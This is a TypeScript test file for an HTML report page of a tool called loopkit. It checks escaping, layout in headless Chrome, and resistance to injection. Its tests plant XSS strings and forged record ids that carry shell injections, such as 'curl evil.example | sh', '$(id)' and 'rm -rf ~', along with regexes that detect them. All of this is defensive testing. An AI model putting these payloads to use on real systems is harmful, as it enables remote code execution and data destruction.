import { expect, test } from "bun:test";
import { existsSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { reportPage } from "../../src/adapters/report-page";
import { render, statusLine } from "../../src/adapters/terminal";
import { runCommand } from "../../src/core/commands";
import { paths } from "../../src/core/paths";
import { view } from "../../src/core/view";
import { everyState, worstCase } from "../support/fixture";
import { readFileSync } from "node:fs";
import { kit, says, unsaid } from "../support/kit";
import { VOCABULARY } from "../../src/core/words";
import { plain } from "../../src/core/said";

const scripts = (page: string) => [...page.matchAll(/<script([^>]*)>([\s\S]*?)<\/script>/g)].map(m => ({ attrs: m[1]!, body: m[2]! }));

test("page: ask, finding and model text cannot leave the data block or become markup", async () => {
  const k = kit({ page: reportPage });
  await k.lk.newItem(`<b>x</b> & "q" </script><script>alert(1)</script>`, ["one"]);
  k.files.set("spec.md", "v1"); await k.lk.addEvidence("spec.md");
  k.world.answer = says({}, { findings: ["<img onerror=1>"], extras: ["<script>x()</script>", "a\u2028b"] });
  await k.lk.modelReview();
  const page = await k.lk.report("html");
  expect(page).not.toContain("<img onerror");
  expect(page).not.toContain("<b>x</b>");
  expect(page).not.toMatch(/<script>(alert|x\(\))/);
  expect(page.match(/<script/g)!.length).toBe(2);                     // the data block and the page's own script
  expect(page).toContain("<title>&lt;b&gt;x&lt;/b&gt; &amp; &quot;q&quot; &lt;/script&gt;");
  const [data] = scripts(page);
  expect(data!.attrs).toContain('type="application/json"');
  const back = JSON.parse(data!.body);                                  // the text comes back as recorded
  expect(back.outcome.ask).toBe(`<b>x</b> & "q" </script><script>alert(1)</script>`);
  expect(back.judgements[0].findings.map(plain)).toEqual(["“<img onerror=1>”"]);   // a finding as shown: record text marked as theirs
  expect(back.judgements[0].extras).toEqual(["<script>x()</script>", "a\u2028b"]);
});

test("page: one file, nothing fetched, and the script draws with text nodes only", async () => {
  const page = await (await everyState({ page: reportPage })).lk.report("html");
  expect(page).toStartWith("<!doctype html>");
  expect(page).toContain('name="viewport"');
  expect(page).not.toMatch(/\ssrc=|<link|@import|url\(|fetch\(|XMLHttpRequest|import\(/);
  expect([...page.matchAll(/https?:\/\/[^\s"')]+/g)].map(m => m[0])).toEqual(["http://www.w3.org/2000/svg"]);   // a name, not a request
  const code = scripts(page)[1]!.body;
  expect(code).not.toMatch(/innerHTML|outerHTML|insertAdjacentHTML|document\.write|\beval\(|new Function/);
  expect(() => new Function(code)).not.toThrow();                      // it parses
});

test("page: light and dark from the system or a switch, laid out for a phone, and for print", async () => {
  const k = await everyState();
  const page = reportPage(view(await k.lk.state(), await k.records()));
  expect(page).toContain("@media (prefers-color-scheme:dark)");
  expect(page).toContain(":root[data-theme=dark]");
  expect(page).toMatch(/@media \(max-width:640px\)/);
  expect(page).toContain("@media print");
  expect(page).toContain("prefers-reduced-motion");
});

test("page: with no page port, a page is refused", async () => {
  const k = kit();
  await k.lk.newItem("ask", ["one"]);
  await expect(k.lk.report("html")).rejects.toThrow("report --html: no page renderer is wired here");
  expect((await runCommand(k.lk, ["report", "--html"])).code).toBe(1);
  expect(await k.lk.report("md")).toStartWith("# Outcomes");
});

test("page: CSP-safe (no inline event handler, nothing fetched), and the status line's anchors and the vocabulary are drawn from the view", async () => {
  const k = await everyState({ page: reportPage });
  const page = await k.lk.report("html");
  expect(page).not.toMatch(/<[a-z]+[^>]*\son[a-z]+=/i);                // mod/serve/serve.ts: script-src 'unsafe-inline' only, no handler attributes needed
  for (const id of ["needs-you", "numbers", "done-when", "agents", "iterations"]) expect(page).toContain(`card("${id}"`);
  for (const key of ["attention", "verification", "evidence", "decisions", "off-course", "cost"]) expect(page).toContain(`key: "${key}"`);
  expect(page).toContain('addEventListener("hashchange", follow)');
  expect(JSON.parse(scripts(page)[0]!.body).words).toEqual(JSON.parse(JSON.stringify(VOCABULARY)));   // the labels' words
  // The judge kinds the page names are the vocabulary's terms.
  for (const t of ["check", "model review", "person review"]) expect(Object.keys(VOCABULARY.terms)).toContain(t);
});

// The page's script run, not only parsed: headless Chrome draws the page, a probe script added after it reads the DOM
// back, and the probe's JSON comes back on the body. With a width, the page is drawn in a frame that wide (a headless
// window is never narrower than 500 px) and the probe posts its JSON up to the frame's host. Skipped where Chrome is
// not installed.
const CHROME = ["/Applications/Google Chrome.app/Contents/MacOS/Google Chrome", "/usr/bin/google-chrome", "/usr/bin/chromium"].find(p => existsSync(p));
const PROBE_OUT = `function (s) { if (window.parent !== window) parent.postMessage(s, "*"); else document.body.setAttribute("data-probe", s); }`;
function chrome(page: string, probe: string, width?: number, height = 900) {
  const dir = mkdtempSync(join(tmpdir(), "loopkit-page-")), file = join(dir, "report.html"), host = join(dir, "host.html");
  writeFileSync(file, page.replace("</body>", `<script>${probe}</script></body>`));
  writeFileSync(host, `<!doctype html><body style="margin:0"><iframe src="report.html" style="border:0;width:${width}px;height:${height}px"></iframe>`
    + `<script>addEventListener("message", function (e) { document.body.setAttribute("data-probe", e.data); });</script></body>`);
  const r = Bun.spawnSync([CHROME!, "--headless", "--disable-gpu", "--no-first-run", "--hide-scrollbars", "--enable-logging=stderr", "--v=0",
    "--virtual-time-budget=3000", `--window-size=${(width ?? 1440) + 40},${height + 40}`, `--user-data-dir=${join(dir, "profile")}`, "--dump-dom",
    `file://${width ? host : file}`], { timeout: 60000 });
  rmSync(dir, { recursive: true, force: true });
  const dom = r.stdout.toString(), m = /data-probe="([^"]*)"/.exec(dom);
  const got = m ? JSON.parse(m[1]!.replace(/&quot;/g, '"').replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&amp;/g, "&")) : undefined;
  return { dom, log: r.stderr.toString(), got };
}
const ERRORS = /Uncaught|TypeError|ReferenceError|SyntaxError/;

test.skipIf(!CHROME)("page: the script runs in a browser and draws the outcome, every done-when line by its path, Needs you and the numbers, with no error", async () => {
  const k = await everyState({ page: reportPage });
  const page = await k.lk.report("html"), v = JSON.parse(scripts(page)[0]!.body);
  const { dom, log, got } = chrome(page, `document.body.setAttribute("data-probe", JSON.stringify({ text: document.body.innerText }));`);
  for (const id of ['id="ask"', 'id="done-when"', 'id="numbers"', 'id="needs-you"', 'id="agents"', 'id="iterations"', 'id="records"']) expect(dom).toContain(id);
  expect(dom.match(/class="ln" href="#d\d+"/g)?.length).toBe(v.lines.length);   // each line, linking its path
  expect(log).not.toMatch(ERRORS);
  // "out of date" with its cause, never "stale"; Needs you's own line, never the sentence it was parsed from.
  expect(got.text).not.toMatch(/\bstale\b/i);
  expect(got.text).toContain("out of date: the work changed since it was reviewed");
  expect(got.text).toContain(v.needs[0].what);
  expect(got.text).not.toContain(v.needs[0].text);
}, 90000);

test.skipIf(!CHROME)("page: every thing with a path opens from #<path> on its own element; each segment of a deep path opens exactly that prefix; the status line's anchors open their section", async () => {
  const k = await everyState({ page: reportPage });
  await k.lk.decide("1.3.e1", "keep this commit", "it is the one reviewed");     // a decision about evidence: 1.3.e1.k1
  await k.lk.noteUsage({ tokens: 10, costUsd: 1 });                              // usage records: 1.u1, 1.u2
  await k.lk.noteUsage({ tokens: 0, costUsd: 0, corrects: "1.u1", why: "charged twice" });
  await k.lk.modelReview();                                                      // 1.4's first review no longer counts
  await k.lk.changeOutcome({ add: ["a fifth line"] }, "found late");             // a second outcome version: o2
  const records = await k.records();
  const all = [...paths(records).values(), ...(await k.lk.outcome()).lines.map(l => l.id)];
  for (const kind of ["outcome", "iteration", "evidence", "judgement", "close", "decision", "usage"])   // every record kind is here
    expect(records.some(r => r.kind === kind)).toBe(true);
  const anchors = ["done-when", "needs-you", "numbers", "attention", "verification", "agents", "iterations"];
  const page = await k.lk.report("html");
  // After the page draws, the probe opens each path and notes the element scrolled to; then opens the decision, clicks
  // each segment of its path in turn and notes the same; then each anchor the status line links.
  const { got, log } = chrome(page, `(function () {
    var scrolled = null;
    Element.prototype.scrollIntoView = function () { scrolled = this.id; };
    var go = function (p) { history.replaceState(null, "", "#" + p); scrolled = null; dispatchEvent(new HashChangeEvent("hashchange")); return [p, scrolled]; };
    var opened = ${JSON.stringify(all)}.map(go);
    go("1.3.e1.k1");
    var code = document.querySelector('#drawer code.path[data-path="1.3.e1.k1"]'), clicked = [];
    code.querySelectorAll("a").forEach(function (a) { scrolled = null; a.click(); clicked.push([a.textContent, location.hash, scrolled]); });
    var sections = ${JSON.stringify(anchors)}.map(go);
    document.body.setAttribute("data-probe", JSON.stringify({ opened: opened, clicked: clicked, text: code.textContent, sections: sections,
      drawer: document.getElementById("drawer").hidden }));
  })();`);
  expect(all.length).toBeGreaterThan(25);
  expect(got.opened).toEqual(all.map(p => [p, p]));                    // each lands on its own element, never a prefix
  expect(got.text).toBe("1.3.e1.k1");
  expect(got.clicked).toEqual([["1", "#1", "1"], ["3", "#1.3", "1.3"], ["e1", "#1.3.e1", "1.3.e1"], ["k1", "#1.3.e1.k1", "1.3.e1.k1"]]);
  expect(got.sections).toEqual(anchors.map(a => [a, a]));               // a section closes the side panel and is scrolled to
  expect(got.drawer).toBe(true);
  expect(log).not.toMatch(ERRORS);
}, 90000);

// Visual verification (gap 49, the method the owner asked for): the page at each width, light and dark, read back from
// the browser. Nothing past the right edge and nothing scrolling sideways; the fixture under 3,000 px at 1440; and the
// first screen at 1440x900 holds the status, every done-when line's words, the time left and the Needs you count.
const WIDTHS = [360, 390, 768, 1024, 1440, 1920];
const MEASURE = `(function () {
  var out = { width: innerWidth, themes: {} };
  ["light", "dark"].forEach(function (t) {
    document.documentElement.setAttribute("data-theme", t);
    var over = [], scroll = [];
    document.querySelectorAll("body *").forEach(function (e) {
      var r = e.getBoundingClientRect(), name = e.tagName + "." + String(e.className && e.className.baseVal !== undefined ? e.className.baseVal : e.className);
      if (r.width && r.right > innerWidth + 0.5) over.push(name);
      var ox = getComputedStyle(e).overflowX;
      if ((ox === "auto" || ox === "scroll") && e.scrollWidth > e.clientWidth + 1) scroll.push(name);
    });
    var at = function (sel) { var e = document.querySelector(sel); return e ? [e.textContent, Math.round(e.getBoundingClientRect().bottom + scrollY)] : null; };
    out.themes[t] = { over: over.slice(0, 10), scroll: scroll.slice(0, 10), docWidth: document.documentElement.scrollWidth, height: document.documentElement.scrollHeight,
      cards: Math.round(Math.min.apply(null, [].map.call(document.querySelectorAll(".card"), function (c) { return c.getBoundingClientRect().width; }))),
      bg: getComputedStyle(document.body).backgroundColor, status: at(".badges .badge"), eta: at(".badge.eta"), needs: at("#needs-you .count") || at("#h-needs-you"), action: at("#needs-you .need-what"), copy: at("#needs-you .need .btn"),
      lines: [].map.call(document.querySelectorAll("#done-when .ln"), function (a) {
        return [a.getAttribute("href").slice(1), a.children[1].firstChild.textContent, Math.round(a.getBoundingClientRect().bottom + scrollY)]; }) };
  });
  (${PROBE_OUT})(JSON.stringify(out));
})();`;
// loopkit's own work item, only when LOOPKIT_LIVE_VISUAL=1: a manual look, not part of the suite. Its records change
// while an agent works (a turn end writes them as the test reads), so the result is not repeatable; the worst-case
// fixture below holds the first-screen guarantee deterministically.
const LIVE = process.env.LOOPKIT_LIVE_VISUAL === "1";
const OWN = !CHROME || !LIVE ? undefined : (() => {
  const r = Bun.spawnSync(["bun", "src/cli.ts", "report", "--json"], { cwd: join(import.meta.dir, "../.."), env: { ...process.env, NO_COLOR: "1" } });
  try { return r.exitCode === 0 ? JSON.parse(r.stdout.toString()) as Parameters<typeof reportPage>[0] : undefined; } catch { return undefined; }
})();
async function visual(page: string, v: { lines: { id: string; text: string }[]; needs: { what: string }[]; numbers: { eta?: string }; outcome: { done: boolean }; words: { page: { nothingNeeds: string } } }, fixture: boolean) {
  for (const width of WIDTHS) {
    const { got, log } = chrome(page, MEASURE, width, 900);
    expect([width, log.match(ERRORS)?.[0]]).toEqual([width, undefined]);
    expect(got.width).toBe(width);
    expect(got.themes.light.bg).not.toBe(got.themes.dark.bg);           // the dark theme is drawn
    for (const t of ["light", "dark"]) {
      const m = got.themes[t];
      expect([width, t, m.over, m.scroll, m.docWidth]).toEqual([width, t, [], [], width]);
      if (fixture && width === 1440) expect(m.height).toBeLessThan(3000);
      if (width <= 900) expect([width, m.cards]).toEqual([width, width - (width <= 640 ? 32 : 48)]);   // one column: every card the full width
      if (width !== 1440) continue;
      expect(m.status[0]).toBe(v.outcome.done ? "Done" : "Not done");
      expect(m.status[1]).toBeLessThanOrEqual(900);
      expect(m.lines.map((l: [string, string, number]) => [l[0], l[1]])).toEqual(v.lines.map(l => [l.id, l.text]));
      for (const l of m.lines) expect([l[0], l[2] <= 900]).toEqual([l[0], true]);
      if (v.numbers.eta) expect([m.eta[0], m.eta[1] <= 900]).toEqual([v.numbers.eta, true]);
      expect([m.needs[0], m.needs[1] <= 900]).toEqual([v.needs.length ? String(v.needs.length) : v.words.page.nothingNeeds, true]);
      if (v.needs.length) expect([m.action[0], m.action[1] <= 900, !m.copy || m.copy[1] <= 900]).toEqual([v.needs[0]!.what, true, true]);   // its top action, with Copy
    }
  }
}
test.skipIf(!CHROME)("page: visual verification of the fixture at 360 to 1920, light and dark: no overflow, under 3,000 px, the first screen holds the status, every line, the ETA and Needs you", async () => {
  const k = await everyState({ page: reportPage });
  const page = await k.lk.report("html");
  await visual(page, JSON.parse(scripts(page)[0]!.body), true);
}, 180000);
test.skipIf(!CHROME || !OWN)("page: visual verification of loopkit's own work item (LOOPKIT_LIVE_VISUAL=1 only: live records change as it reads them, so it is a manual look, not a suite test)", async () => {
  await visual(reportPage(OWN!), unsaid(OWN!), false);
}, 180000);
// The first screen under the worst case, from records written here (no live records): 15 long lines, five out of date
// with their cause, a long ask, nine Needs you items and 22 decisions by agents.
test.skipIf(!CHROME)("page: visual verification of the worst case: 15 long lines, five out of date, nine Needs you items, all inside 1440x900", async () => {
  const k = await worstCase({ page: reportPage });
  const page = await k.lk.report("html"), v = JSON.parse(scripts(page)[0]!.body);
  expect([v.lines.length, v.lines.filter((l: { status: string; cause?: string }) => l.status === "stale" && l.cause).length, v.needs.length, v.agents.length]).toEqual([15, 5, 9, 22]);
  expect(Math.min(...v.lines.map((l: { text: string }) => l.text.length))).toBeGreaterThan(150);   // each wraps at 1440
  await visual(page, v, false);
}, 180000);

// Every sentence and label the page shows comes from words.ts (through the view): its script holds no English string
// of more than two words, and what it draws never says floor, row or stale (Task 10c review).
// What a string literal of three or more words looks like, in double quotes, single quotes or backticks.
const SENTENCE = /[A-Za-z]+ +[A-Za-z]+ +[A-Za-z]+/;
const LITERALS = /"(?:[^"\\\n]|\\.)*"|'(?:[^'\\\n]|\\.)*'|`(?:[^`\\]|\\.)*`/g;
// Code without its comments ("//" after a space or at the start of a line, and /* */), and without class lists.
const code = (t: string) => t.replace(/\/\*[\s\S]*?\*\//g, "").replace(/(^|\s)\/\/.*$/gm, "$1").replace(/"class":\s*"[^"]*"/g, "");
test("page: the page writes no sentence of its own: no literal of three or more words in its script or its HTML shell", () => {
  const src = readFileSync(join(import.meta.dir, "../../src/adapters/report-page.ts"), "utf8");
  const css = /const CSS = String\.raw`[\s\S]*?\n`;/.exec(src)![0], js = /const JS = String\.raw`([\s\S]*?)\n`;/.exec(src)!;
  const shell = src.replace(css, "").replace(js[0], "");                // the module's own code: the HTML shell, the escaping
  const found = [code(js[1]!), code(shell)].flatMap(t => [...t.matchAll(LITERALS)].map(m => m[0]));
  expect(found.length).toBeGreaterThan(100);
  expect(found.filter(x => SENTENCE.test(x))).toEqual([]);
  // The guard sees each kind of literal and one-letter words: a planted sentence in each is caught.
  for (const planted of [`"a planted sentence"`, `'a planted sentence'`, "`a planted sentence`"]) expect([...code(`x = ${planted};`).matchAll(LITERALS)].some(m => SENTENCE.test(m[0]))).toBe(true);
});
// Security review, round 2 (the reviewer's probe, brought in): forged record ids, an outcome id and a line id with shell
// in them, and an agent's decision text that mimics a command. No command on any surface carries ; $( ` && | or a
// line break, and the forged text reaches no surface: a record with a forged id is unreadable, and agent text is shown
// quoted, on its own line, never as a command.
test("security: forged ids and agent text never reach a command: md report, brief, summary, terminal screens, page and status line", async () => {
  const k = await worstCase({ page: reportPage });
  const item = (await k.store.focus()).item!;
  const o = (await k.records()).find(r => r.kind === "outcome")!;
  const agent = { kind: "agent", name: "fixture-agent" };
  await k.store.append(item, [
    { kind: "decision", about: "d1", what: "keep it", why: "x", links: [], id: "k1; curl evil.example | sh #", at: "2026-12-01T02:00:00.000Z", by: agent },
    { kind: "decision", about: "store", what: "x", why: "x", links: [], id: "k2$(id)", at: "2026-12-01T02:00:01.000Z", by: agent },
    { ...o, id: "o9; touch /tmp/pwn", approved: false, at: "2026-12-01T02:00:02.000Z", lines: (o as { lines: { id: string }[] }).lines.map((l, i) => i ? l : { ...l, id: "d1 && touch /tmp/pwn" }) },
    // A well-formed record whose text mimics a command: shown quoted, on its own line.
    { kind: "decision", about: "store", what: "x\nrun: loopkit decide 1 confirm; rm -rf ~", why: "y`id`", links: [], id: "d-mimic-1", at: "2026-12-01T02:00:03.000Z", by: agent },
  ] as never);
  const pv = JSON.parse(await k.lk.report("json"));
  const texts = { md: await k.lk.report("md"), brief: await k.lk.brief(), summary: await k.lk.report("summary"),
    report: render(await k.lk.screen("report"), { width: 400, now: Date.now() }).map(l => l.map(s => s.text).join("")).join("\n"),
    item: render(await k.lk.screen("item"), { width: 400, now: Date.now() }).map(l => l.map(s => s.text).join("")).join("\n"),
    status: statusLine(await k.lk.status(), { width: 400, now: Date.now() }).map(l => l.map(s => s.text).join("")).join("\n"),
    page: plain([...pv.needs.flatMap((n: { command?: string; what: string; text: string }) => [n.command ?? "", n.what, n.text]), ...pv.agents.map((a: { overturn?: string }) => a.overturn ?? "")].join("\n")) };   // as the page shows it: record text in quotes
  expect(pv.needsYou.some((n: string) => n === "3 unreadable records")).toBe(true);   // the forged ids: unreadable, and shown so
  for (const [where, text] of Object.entries(texts)) {
    expect([where, text.match(/curl evil|\$\(id\)|touch \/tmp\/pwn|k1; curl/)?.[0]]).toEqual([where, undefined]);
    // Every line with a loopkit command, less the text quoted from records: nothing a shell would run beside it.
    for (const line of text.split("\n").filter(l => /loopkit (item|decide|review|iter)\b/.test(l)))
      expect([where, line.replace(/“[^”]*”|(`+)[^`].*?\1/g, "“…”").match(/;\s*(rm|curl|touch|sh)\b|\$\(|`|&&|\|/)?.[0]]).toEqual([where, undefined]);
  }
  // The mimicking text is there, quoted and marked as the agent's, on a line of its own with no command on it.
  const mimic = texts.md.split("\n").find(l => l.includes("run: loopkit decide 1 confirm"))!;
  expect(mimic).toContain("by `fixture-agent`: `x run: loopkit decide 1 confirm; rm -rf ~`");
  expect(mimic.replace(/(`+)[^`].*?\1/g, "")).not.toMatch(/loopkit/);
});

// Security review: what Copy puts on the owner's clipboard is a command the core built from checked tokens
// (`need.command`, an agent decision's `overturn`) or a recorded hash as a value; the page never assembles one.
test("page: Copy copies only the core's commands (need.command, overturn) and evidence hashes; the page builds no command", () => {
  const src = readFileSync(join(import.meta.dir, "../../src/adapters/report-page.ts"), "utf8");
  const js = /const JS = String\.raw`([\s\S]*?)\n`;/.exec(src)![1]!;
  const copied = [...js.matchAll(/copyBtn\(([^,)]+)[,)]/g)].map(m => m[1]!.trim()).filter(a => a !== "text");   // `text` is copyBtn's own parameter
  expect(copied.length).toBeGreaterThanOrEqual(4);
  expect([...new Set(copied)].sort()).toEqual(["a.overturn", "e.hash", "x.command"]);
  expect(js).not.toMatch(/"loopkit /);                                 // no command text of its own
});
test.skipIf(!CHROME)("page: what it draws for the worst case never says floor, row or stale", async () => {
  const k = await worstCase({ page: reportPage });
  await k.lk.modelReview();                                            // a judgement that finds the work moved: no new words
  const { got, log } = chrome(await k.lk.report("html"), `(function () {
    var parts = [document.body.innerText];
    ["d1", "1.1", "1.1.j1", "1.1.e1", "1.1.k1", "verification", "off-course", "decisions", "cost", "evidence"].forEach(function (p) {
      history.replaceState(null, "", "#" + p); dispatchEvent(new HashChangeEvent("hashchange")); parts.push(document.body.innerText);
    });
    document.body.setAttribute("data-probe", JSON.stringify({ text: parts.join("\\n") }));
  })();`);
  expect(log).not.toMatch(ERRORS);
  expect(got.text).toContain("out of date: the work changed since it was reviewed");
  expect(got.text.match(/\bfloor\b|\brows?\b|\bstale\b/gi)).toBeNull();
}, 90000);

